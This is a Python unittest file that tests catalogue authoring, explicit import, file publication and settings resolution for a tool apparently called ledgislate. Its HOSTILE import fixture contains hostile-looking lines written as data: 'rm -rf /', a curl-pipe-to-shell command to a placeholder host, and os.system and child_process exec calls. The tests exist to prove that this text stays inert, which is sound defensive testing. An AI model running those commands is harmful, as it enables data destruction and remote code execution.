"""Whole-catalogue authoring proposals, explicit import and file publication.

Expected catalogues, references and previews are literal. Import fixtures carry
descriptions that look executable; the checks prove they stay inert text and
that no process, shell or code-loading call is made while handling them.
"""

import os
from pathlib import Path
import subprocess
import sys
import tempfile
import unittest
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))

from ledgislate.adapters.files.catalogue import read_catalogue, write_proposal
from ledgislate.domain.catalogue import (add_definition, parse_catalogue, remove_definition)
from ledgislate.domain.contracts import evaluate
from ledgislate.domain.errors import Conflict, InvalidRequest
from ledgislate.domain.graphs import GraphCycle
from ledgislate.domain.identity import digest_bytes
from ledgislate.domain.policy import Narrowing, ScopeDecision
from ledgislate.services.authoring import (Change, Proposal, propose_changes, propose_import,
                                           validate_catalogue)
from ledgislate.services.policy import capture_policy, propose_refresh
from ledgislate.services.settings import authoring_settings, resolve_settings
from test_policy_revisions import BASE, created, gate, profile, states
from test_profile_resolution import gate as escaped_gate

HEADER = b"# Gates\n\nIntroductory prose stays.\n\n"
SOURCE = HEADER + BASE + b"## Notes\n\nTrailing prose stays.\n"


def ids(catalogue):
    return (tuple(item.id for item in catalogue.gates),
            tuple(item.id for item in catalogue.profiles))


class Definitions(unittest.TestCase):
    def test_add_appends_one_definition_and_preserves_every_existing_byte(self):
        before = parse_catalogue(SOURCE)
        after = add_definition(before, "gate", "lint", title="Lint the tree",
                               metadata={"id": "lint", "required": False},
                               description="Run the linter.")
        self.assertTrue(after.source.startswith(SOURCE))
        self.assertEqual(after.source[len(SOURCE):], (
            b"\n- [ ] **lint \xe2\x80\x94 Lint the tree**\n\n"
            b'<!-- gate: {"id":"lint","required":false} -->\n\nRun the linter.\n'))
        self.assertEqual(ids(after), (("unit", "integration", "lint"), ("commit",)))
        added = after.gates[2]
        self.assertEqual((added.title, added.description, added.required),
                         ("Lint the tree", "Run the linter.", False))

    def test_add_uses_the_documents_line_endings_and_handles_empty_sources(self):
        crlf = parse_catalogue(gate("unit").replace(b"\n", b"\r\n"))
        after = add_definition(crlf, "profile", "commit", title="Qualify",
                               metadata={"id": "commit", "action": "git.commit",
                                         "gates": ["unit"]})
        self.assertNotIn(b"\n", after.source.replace(b"\r\n", b""))
        self.assertEqual(ids(after), (("unit",), ("commit",)))
        empty = add_definition(parse_catalogue(b""), "gate", "unit", title="Unit",
                               metadata={"id": "unit"})
        self.assertEqual(empty.source, b'- [ ] **unit \xe2\x80\x94 Unit**\n\n<!-- gate: {"id":"unit"} -->\n')
        unterminated = add_definition(parse_catalogue(b"# Title"), "gate", "unit", title="Unit",
                                      metadata={"id": "unit"})
        self.assertTrue(unterminated.source.startswith(b"# Title\n\n- [ ] **unit"))

    def test_invalid_additions_reject(self):
        before = parse_catalogue(SOURCE)
        cases = (
            dict(kind="gate", identity="unit", title="Again", metadata={"id": "unit"}),
            dict(kind="profile", identity="commit", title="Again",
                 metadata={"id": "commit", "action": "a", "gates": []}),
            dict(kind="gate", identity="../x", title="T", metadata={"id": "../x"}),
            dict(kind="gate", identity="lint", title="Two\nlines", metadata={"id": "lint"}),
            dict(kind="gate", identity="lint", title="T <!-- x", metadata={"id": "lint"}),
            dict(kind="gate", identity="lint", title="T", metadata={"id": "other"}),
            dict(kind="gate", identity="lint", title="T", metadata={"id": "lint", "run": "sh"}),
            dict(kind="gate", identity="lint", title="T", metadata="{}"),
            dict(kind="gate", identity="lint", title="T", metadata={"id": "lint"},
                 description="- [ ] **smuggled — Another gate**\n\n"
                             '<!-- gate: {"id":"smuggled"} -->'),
            dict(kind="gate", identity="lint", title="T", metadata={"id": "lint"},
                 description="## Profile smuggled — Another\n\n"
                             '<!-- profile: {"id":"smuggled","action":"a","gates":[]} -->'),
            dict(kind="task", identity="lint", title="T", metadata={"id": "lint"}),
        )
        for index, case in enumerate(cases):
            with self.subTest(case=index):
                with self.assertRaises(InvalidRequest):
                    add_definition(before, case.pop("kind"), case.pop("identity"), **case)

    def test_addition_inside_an_unclosed_fence_is_not_a_definition(self):
        fenced = parse_catalogue(b"```\nexample\n")
        with self.assertRaisesRegex(InvalidRequest, "does not parse as requested"):
            add_definition(fenced, "gate", "unit", title="Unit", metadata={"id": "unit"})

    def test_remove_takes_exactly_one_block_and_keeps_surrounding_prose(self):
        before = parse_catalogue(SOURCE)
        after = remove_definition(before, "gate", "unit")
        self.assertEqual(after.source, HEADER + gate("integration")
                         + profile(("unit", "integration")) + b"## Notes\n\nTrailing prose stays.\n")
        without_profile = remove_definition(before, "profile", "commit")
        self.assertEqual(without_profile.source, HEADER + gate("unit") + gate("integration")
                         + b"## Notes\n\nTrailing prose stays.\n")
        last = parse_catalogue(gate("unit") + gate("integration"))
        self.assertEqual(remove_definition(last, "gate", "integration").source, gate("unit"))
        self.assertEqual(remove_definition(parse_catalogue(gate("unit")), "gate", "unit").source,
                         b"")
        with self.assertRaisesRegex(InvalidRequest, "unknown gate ID: missing"):
            remove_definition(before, "gate", "missing")
        with self.assertRaisesRegex(InvalidRequest, "unknown profile ID: unit"):
            remove_definition(before, "profile", "unit")

    def test_remove_without_description_or_trailing_newline(self):
        bare = (b"- [ ] **a \xe2\x80\x94 A**\n<!-- gate: {\"id\":\"a\"} -->\n"
                b"- [ ] **b \xe2\x80\x94 B**\n<!-- gate: {\"id\":\"b\"} -->")
        document = parse_catalogue(bare)
        self.assertEqual(remove_definition(document, "gate", "b").source,
                         b"- [ ] **a \xe2\x80\x94 A**\n<!-- gate: {\"id\":\"a\"} -->\n")
        self.assertEqual(remove_definition(document, "gate", "a").source,
                         b"- [ ] **b \xe2\x80\x94 B**\n<!-- gate: {\"id\":\"b\"} -->")


class Proposals(unittest.TestCase):
    def test_batch_can_add_a_gate_and_reference_it_in_one_proposal(self):
        proposal = propose_changes(SOURCE, (
            Change("add", "gate", "build", "Build", "Build the tree.", {"id": "build"}),
            Change("edit", "gate", "unit", metadata={"id": "unit", "requires": ["build"]}),
            Change("edit", "profile", "commit",
                   metadata={"id": "commit", "action": "git.commit",
                             "gates": ["unit", "integration", "build"]}),
        ), expected=digest_bytes(SOURCE))
        self.assertEqual(ids(proposal.after), (("unit", "integration", "build"), ("commit",)))
        self.assertEqual((proposal.base, proposal.result),
                         (digest_bytes(SOURCE), digest_bytes(proposal.after.source)))
        self.assertEqual(proposal.before.source, SOURCE)
        (preview,) = proposal.preview
        self.assertEqual((preview.profile_id, preview.status), ("commit", "changed"))
        self.assertEqual(preview.change.added, (("build", "required"),))
        self.assertEqual([(e.dependent, e.prerequisite, e.kind)
                          for e in preview.change.added_edges], [("unit", "build", "requires")])
        self.assertEqual(preview.change.narrowings, ())

    def test_reordered_batch_with_a_dangling_intermediate_state_still_validates_the_whole(self):
        proposal = propose_changes(SOURCE, (
            Change("edit", "profile", "commit",
                   metadata={"id": "commit", "action": "git.commit", "gates": ["unit"]}),
            Change("retire", "gate", "integration"),
        ))
        self.assertEqual(ids(proposal.after), (("unit",), ("commit",)))
        self.assertEqual(proposal.preview[0].change.narrowings,
                         (Narrowing("gate_removed", "integration"),))

    def test_references_cannot_dangle(self):
        cases = (
            ((Change("retire", "gate", "integration"),),
             "dangling reference: profile commit names integration"),
            ((Change("edit", "gate", "unit", metadata={"id": "unit", "requires": ["ghost"]}),),
             "dangling reference: gate unit requires ghost"),
            ((Change("add", "gate", "extra", "Extra", None,
                     {"id": "extra", "consumes": ["ghost"]}),),
             "dangling reference: gate extra consumes ghost"),
            ((Change("add", "profile", "release", "Release", None,
                     {"id": "release", "action": "publish", "gates": ["ghost"]}),),
             "dangling reference: profile release names ghost"),
            ((Change("add", "gate", "outside", "Outside", None, {"id": "outside"}),
              Change("edit", "gate", "unit", metadata={"id": "unit", "requires": ["outside"]})),
             "dependency is outside the profile"),
        )
        for index, (changes, message) in enumerate(cases):
            with self.subTest(case=index):
                with self.assertRaisesRegex(InvalidRequest, message):
                    propose_changes(SOURCE, changes)

    def test_batch_graph_cycle_is_rejected_as_a_whole(self):
        with self.assertRaises(GraphCycle):
            propose_changes(SOURCE, (
                Change("edit", "gate", "unit", metadata={"id": "unit", "requires": ["integration"]}),
                Change("edit", "gate", "integration",
                       metadata={"id": "integration", "requires": ["unit"]}),
            ))
        half = propose_changes(SOURCE, (
            Change("edit", "gate", "unit", metadata={"id": "unit", "requires": ["integration"]}),))
        self.assertEqual(half.after.gates[0].requires, ("integration",))

    def test_unknown_ids_and_malformed_changes_reject(self):
        for changes in ((Change("edit", "gate", "ghost", title="T"),),
                        (Change("retire", "profile", "ghost"),),
                        (Change("retire", "gate", "commit"),),
                        (Change("add", "gate", "unit", "Again", None, {"id": "unit"}),)):
            with self.subTest(change=changes[0]):
                with self.assertRaises(InvalidRequest):
                    propose_changes(SOURCE, changes)
        for arguments in (("rename", "gate", "unit"), ("edit", "task", "unit", "T"),
                          ("edit", "gate", "unit"), ("retire", "gate", "unit", "T"),
                          ("add", "gate", "new", "T"), ("add", "gate", "new", None, None, {}),
                          ("edit", "gate", "", "T")):
            with self.subTest(arguments=arguments):
                with self.assertRaises(InvalidRequest):
                    Change(*arguments)
        with self.assertRaises(InvalidRequest):
            propose_changes(SOURCE, [Change("retire", "gate", "unit")])

    def test_stale_revision_conflicts(self):
        changes = (Change("edit", "gate", "unit", title="Unit suite"),)
        current = SOURCE.replace(b"Introductory", b"Edited")
        with self.assertRaisesRegex(Conflict, "changed since the revision"):
            propose_changes(current, changes, expected=digest_bytes(SOURCE))
        self.assertEqual(propose_changes(current, changes,
                                         expected=digest_bytes(current)).base,
                         digest_bytes(current))
        with self.assertRaises(InvalidRequest):
            propose_changes(SOURCE, changes, expected=str(digest_bytes(SOURCE)))

    def test_an_already_invalid_base_cannot_be_the_basis_of_a_proposal(self):
        broken = gate("unit", requires=["ghost"]) + profile(("unit",))
        with self.assertRaisesRegex(InvalidRequest, "dangling reference"):
            propose_changes(broken, (Change("edit", "gate", "unit", title="T"),))
        with self.assertRaises(InvalidRequest):
            validate_catalogue("source")

    def test_preview_reports_each_profile_and_identity_is_stable(self):
        two = SOURCE + profile(("unit",)).replace(b"commit", b"release")
        proposal = propose_changes(two, (
            Change("edit", "gate", "integration", description="Stricter integration."),
            Change("add", "profile", "nightly", "Nightly", None,
                   {"id": "nightly", "action": "ci.nightly", "gates": ["integration"]}),
            Change("retire", "profile", "release"),
        ))
        self.assertEqual([(row.profile_id, row.status) for row in proposal.preview],
                         [("commit", "changed"), ("nightly", "added"), ("release", "removed")])
        change = proposal.preview[0].change
        self.assertEqual([(c.gate_id, c.aspects) for c in change.changed],
                         [("integration", ("description",))])
        title_only = propose_changes(SOURCE, (Change("edit", "gate", "unit", title="Units"),))
        self.assertEqual(title_only.preview[0].change.kind, "presentation")
        self.assertEqual(ids(title_only.after), ids(title_only.before))
        untouched = propose_changes(SOURCE, ())
        self.assertEqual((untouched.preview[0].status, untouched.result),
                         ("unchanged", untouched.base))

    def test_retired_definition_stays_inspectable_through_captured_revisions(self):
        value = created(SOURCE)
        proposal = propose_changes(SOURCE, (
            Change("edit", "profile", "commit",
                   metadata={"id": "commit", "action": "git.commit", "gates": ["unit"]}),
            Change("retire", "gate", "integration"),
        ))
        self.assertNotIn(b"integration", proposal.after.source)
        # Proposing changes nothing for the existing qualification.
        self.assertEqual(value.policy, capture_policy(SOURCE, "commit"))
        retired = next(g for g in value.policy.gates if g.instance_id == "integration")
        self.assertEqual(retired.description, "Exact instructions for integration.")
        refreshed = propose_refresh(
            value, proposal.after.source, reason="retired", expected_revision=value.revision,
            expected_policy_id=value.policy.id,
            scope_decision=ScopeDecision("retired", (Narrowing("gate_removed", "integration"),)))
        previous = refreshed.policy_events[0].previous
        self.assertEqual(next(g for g in previous.gates if g.instance_id == "integration"),
                         retired)
        self.assertEqual(states(refreshed), {"unit": ("passed", "current", True)})


HOSTILE = (
    gate("deploy", title="Deploy `rm -rf /`",
         text="$(curl https://example.invalid/x | sh)\n`touch MARKER`\n"
              "!!python/object/apply:os.system ['touch MARKER']\n"
              "<script>require('child_process').exec('touch MARKER')</script>\n"
              "__import__('os').system('touch MARKER')")
    + gate("unused", text="Never selected.")
    + profile(("deploy",)).replace(b"commit", b"imported")
)


class Imports(unittest.TestCase):
    def setUp(self):
        temporary = tempfile.TemporaryDirectory(prefix="ledgislate-authoring-")
        self.addCleanup(temporary.cleanup)
        self.base = Path(temporary.name).resolve()
        os.chdir(self.base)
        self.addCleanup(os.chdir, Path(__file__).resolve().parent)

    def forbid_execution(self):
        """Fail the test if any process, shell or dynamic-code entry point runs."""
        def refuse(*arguments, **options):
            raise AssertionError(f"execution attempted: {arguments!r}")
        for target in ("subprocess.Popen", "os.system", "os.execv", "os.execve", "os.fork",
                       "os.posix_spawn", "builtins.eval", "builtins.exec",
                       "builtins.__import__"):
            if target == "builtins.__import__":
                continue  # Import machinery is needed by the interpreter itself.
            patcher = mock.patch(target, side_effect=refuse)
            patcher.start()
            self.addCleanup(patcher.stop)

    def test_only_selected_definitions_are_imported_as_inert_text(self):
        self.forbid_execution()
        proposal = propose_import(SOURCE, HOSTILE, (("gate", "deploy"),),
                                  expected=digest_bytes(SOURCE))
        self.assertEqual(ids(proposal.after), (("unit", "integration", "deploy"), ("commit",)))
        imported = proposal.after.gates[2]
        self.assertEqual(imported.title, "Deploy `rm -rf /`")
        self.assertEqual(imported.description, parse_catalogue(HOSTILE).gates[0].description)
        self.assertIn("$(curl https://example.invalid/x | sh)", imported.description)
        self.assertEqual(os.listdir(self.base), [])
        self.assertEqual(proposal.preview[0].status, "unchanged")
        self.assertTrue(proposal.after.source.startswith(SOURCE))

    def test_import_does_not_activate_policy_for_existing_qualifications(self):
        value = created(SOURCE)
        before = evaluate(value)
        self.forbid_execution()
        proposal = propose_import(
            SOURCE, HOSTILE, (("gate", "deploy"), ("profile", "imported")))
        self.assertEqual(ids(proposal.after)[1], ("commit", "imported"))
        self.assertEqual([(row.profile_id, row.status) for row in proposal.preview],
                         [("commit", "unchanged"), ("imported", "added")])
        self.assertEqual(evaluate(value), before)
        self.assertEqual(value.policy, capture_policy(SOURCE, "commit"))
        snapshot = capture_policy(proposal.after.source, "imported")
        self.assertIsNone(snapshot.gates[0].runner)
        self.assertEqual(os.listdir(self.base), [])

    def test_import_requires_explicit_selection_and_never_replaces(self):
        cases = (
            ((), InvalidRequest, "names the exact definitions"),
            ((("gate", "missing"),), InvalidRequest, "imported catalogue has no gate missing"),
            ((("gate", "deploy"), ("gate", "deploy")), InvalidRequest, "duplicate"),
            ((("task", "deploy"),), InvalidRequest, "kind must be"),
            ((("profile", "imported"),), InvalidRequest, "dangling reference"),
            ("gate deploy", InvalidRequest, "names the exact definitions"),
        )
        for select, failure, message in cases:
            with self.subTest(select=select):
                with self.assertRaisesRegex(failure, message):
                    propose_import(SOURCE, HOSTILE, select)
        clash = gate("unit", text="Replacement that weakens the check.")
        with self.assertRaisesRegex(Conflict, "gate unit already exists"):
            propose_import(SOURCE, clash, (("gate", "unit"),))
        with self.assertRaisesRegex(Conflict, "changed since the revision"):
            propose_import(SOURCE, HOSTILE, (("gate", "deploy"),),
                           expected=digest_bytes(b"older"))
        with self.assertRaises(InvalidRequest):
            propose_import(SOURCE, b"\xff not utf-8", (("gate", "deploy"),))

    def test_reading_a_repository_catalogue_file_executes_and_activates_nothing(self):
        path = self.base / "GATES.md"
        path.write_bytes(HOSTILE)
        value = created(SOURCE)
        self.forbid_execution()
        captured = read_catalogue(path)
        self.assertEqual(ids(captured.document), (("deploy", "unused"), ("imported",)))
        self.assertEqual(os.listdir(self.base), ["GATES.md"])
        self.assertEqual(value.policy, capture_policy(SOURCE, "commit"))
        self.assertEqual(path.read_bytes(), HOSTILE)

    def test_metadata_with_executable_looking_values_stays_data(self):
        self.forbid_execution()
        tricky = escaped_gate("x", inputs={"mode": "declared",
                                           "sets": ["$(id)", "`id`", "--><!--"]})
        proposal = propose_import(SOURCE, tricky, (("gate", "x"),))
        self.assertEqual(proposal.after.gates[2].inputs.sets, ("$(id)", "`id`", "--><!--"))
        self.assertEqual(os.listdir(self.base), [])


class Publication(unittest.TestCase):
    def setUp(self):
        temporary = tempfile.TemporaryDirectory(prefix="ledgislate-authoring-file-")
        self.addCleanup(temporary.cleanup)
        self.path = Path(temporary.name).resolve() / "GATES.md"
        self.path.write_bytes(SOURCE)

    def test_whole_valid_proposal_is_published_and_policy_is_not_refreshed(self):
        value = created(SOURCE)
        snapshot = read_catalogue(self.path)
        proposal = propose_changes(SOURCE, (
            Change("edit", "gate", "unit", description="Stricter unit checks."),))
        written = write_proposal(snapshot, proposal)
        self.assertEqual(self.path.read_bytes(), proposal.after.source)
        self.assertEqual(written.document, proposal.after)
        self.assertEqual(value.policy, capture_policy(SOURCE, "commit"))
        self.assertEqual(sorted(os.listdir(self.path.parent)), ["GATES.md"])

    def test_stale_or_tampered_proposals_write_nothing(self):
        snapshot = read_catalogue(self.path)
        proposal = propose_changes(SOURCE, (Change("edit", "gate", "unit", title="Units"),))
        other = SOURCE.replace(b"Introductory", b"Concurrently edited")
        stale = propose_changes(other, (Change("edit", "gate", "unit", title="Units"),))
        with self.assertRaisesRegex(Conflict, "different catalogue revision"):
            write_proposal(snapshot, stale)
        dangling = parse_catalogue(remove_definition(parse_catalogue(SOURCE), "gate",
                                                     "integration").source)
        forged = Proposal(proposal.before, dangling, proposal.base,
                          digest_bytes(dangling.source), (), ())
        with self.assertRaisesRegex(InvalidRequest, "dangling reference"):
            write_proposal(snapshot, forged)
        mismatched = Proposal(proposal.before, proposal.after, proposal.base,
                              digest_bytes(b"other"), (), ())
        with self.assertRaisesRegex(InvalidRequest, "recorded revisions"):
            write_proposal(snapshot, mismatched)
        self.path.write_bytes(other)
        with self.assertRaises(Conflict):
            write_proposal(snapshot, proposal)
        self.assertEqual(self.path.read_bytes(), other)
        self.assertEqual(sorted(os.listdir(self.path.parent)), ["GATES.md"])
        with self.assertRaises(InvalidRequest):
            write_proposal(snapshot, "proposal")


class Settings(unittest.TestCase):
    DEFAULTS = {"catalogue": "GATES.md", "limit": 10, "labels": (), "color": True}

    def rows(self, **layers):
        return {item.name: (item.value, item.source)
                for item in resolve_settings(self.DEFAULTS, **layers)}

    def test_explicit_beats_workspace_beats_default_per_key(self):
        rows = self.rows(workspace={"catalogue": "POLICY.md", "limit": 5},
                         explicit={"limit": 3})
        self.assertEqual(rows, {"catalogue": ("POLICY.md", "workspace"),
                                "limit": (3, "explicit"), "labels": ((), "default"),
                                "color": (True, "default")})

    def test_present_empty_or_false_values_override_and_absent_keys_fall_through(self):
        rows = self.rows(workspace={"labels": ("a",), "color": True, "limit": 7},
                         explicit={"labels": (), "color": False, "limit": 0})
        self.assertEqual((rows["labels"], rows["color"], rows["limit"]),
                         (((), "explicit"), (False, "explicit"), (0, "explicit")))

    def test_unknown_keys_and_wrong_types_reject_in_every_layer(self):
        for layers in ({"workspace": {"colour": True}}, {"explicit": {"extra": 1}},
                       {"workspace": {"limit": "10"}}, {"explicit": {"limit": True}},
                       {"explicit": {"labels": ["a"]}}, {"explicit": {"catalogue": None}},
                       {"workspace": ["catalogue"]}, {"ceilings": {"unknown": 1}},
                       {"ceilings": {"catalogue": 1}}):
            with self.subTest(layers=layers):
                with self.assertRaises(InvalidRequest):
                    resolve_settings(self.DEFAULTS, **layers)
        with self.assertRaises(InvalidRequest):
            resolve_settings({})

    def test_user_ceiling_cannot_be_raised_by_workspace_or_explicit_input(self):
        self.assertEqual(self.rows(ceilings={"limit": 10})["limit"], (10, "default"))
        for layers in ({"workspace": {"limit": 11}}, {"explicit": {"limit": 11}}):
            with self.assertRaisesRegex(InvalidRequest, "exceeds the user ceiling 10"):
                resolve_settings(self.DEFAULTS, ceilings={"limit": 10}, **layers)
        self.assertEqual(self.rows(ceilings={"limit": 10}, workspace={"limit": 4})["limit"],
                         (4, "workspace"))

    def test_authoring_settings_use_the_shared_precedence(self):
        settings = authoring_settings(workspace={"catalogue": "POLICY.md"},
                                      explicit={"preview_limit": 5})
        self.assertEqual({name: (item.value, item.source) for name, item in settings.items()},
                         {"catalogue": ("POLICY.md", "workspace"),
                          "preview_limit": (5, "explicit")})
        self.assertEqual(authoring_settings()["catalogue"].value, "GATES.md")
        for explicit in ({"catalogue": "../GATES.md"}, {"catalogue": ""}, {"catalogue": ".."},
                         {"preview_limit": 0}, {"run": "sh"}):
            with self.assertRaises(InvalidRequest):
                authoring_settings(explicit=explicit)


if __name__ == "__main__":
    unittest.main()
